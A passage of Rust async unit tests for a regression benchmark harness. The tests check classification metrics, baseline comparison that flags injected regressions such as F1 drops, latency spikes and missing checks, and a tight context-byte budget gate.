        assert!((mixed.recall - 0.75).abs() < 1e-9);
        assert!((mixed.f1_score - 0.75).abs() < 1e-9);
    }

    #[tokio::test]
    async fn baseline_comparison_passes_on_clean_run_and_flags_all_regression_types() {
        let baseline_run = run_regression_benchmark().await;
        let baseline = BenchmarkBaseline::from_report("golden-v1", &baseline_run);

        let clean_run = run_regression_benchmark().await;
        let clean_cmp = compare_against_baseline(&baseline, &clean_run);
        assert!(
            !clean_cmp.regressed,
            "clean run should not regress: {:?}",
            clean_cmp.findings
        );

        // Mutate a cloned report to inject F1 drop, new FN, latency spike, context overflow,
        // broken determinism, and a missing check.
        let mut degraded = clean_run.clone();
        if let Some(c2) = degraded.checks.iter_mut().find(|c| c.id == "BENCH-02") {
            c2.metrics = Some(ClassificationMetrics::from_counts(4, 1, 4, 2));
            c2.passed = false;
        }
        if let Some(c4) = degraded.checks.iter_mut().find(|c| c.id == "BENCH-04") {
            c4.context_bytes = Some(DEFAULT_MAX_CONTEXT_BYTES + 1024);
            c4.duration_ms = DEFAULT_MAX_LATENCY_MS + 500;
            c4.within_latency_budget = false;
        }
        if let Some(c6) = degraded.checks.iter_mut().find(|c| c.id == "BENCH-06") {
            c6.deterministic = false;
        }
        degraded.checks.retain(|c| c.id != "BENCH-05");

        let cmp = compare_against_baseline(&baseline, &degraded);
        assert!(cmp.regressed);
        let kinds: Vec<RegressionKind> = cmp.findings.iter().map(|f| f.kind).collect();
        assert!(kinds.contains(&RegressionKind::F1Drop));
        assert!(kinds.contains(&RegressionKind::NewFalseNegative));
        assert!(kinds.contains(&RegressionKind::CheckFailed));
        assert!(kinds.contains(&RegressionKind::LatencyRegression));
        assert!(kinds.contains(&RegressionKind::ContextBudgetExceeded));
        assert!(kinds.contains(&RegressionKind::DeterminismBroken));
        assert!(kinds.contains(&RegressionKind::MissingCheck));
    }

    #[tokio::test]
    async fn tight_context_byte_budget_gate_fails_distiller_check() {
        let tight = BenchmarkBudget {
            max_latency_ms: DEFAULT_MAX_LATENCY_MS,
            max_context_bytes: 128,
            min_f1_score: DEFAULT_MIN_F1_SCORE,
        };
        let rep = run_regression_benchmark_with_budget(&tight).await;
        assert!(!rep.all_passed);
        assert!(!rep.budget_satisfied);
        let distiller = rep.checks.iter().find(|c| c.id == "BENCH-04");
        assert!(distiller.is_some_and(|c| !c.passed));
    }
}
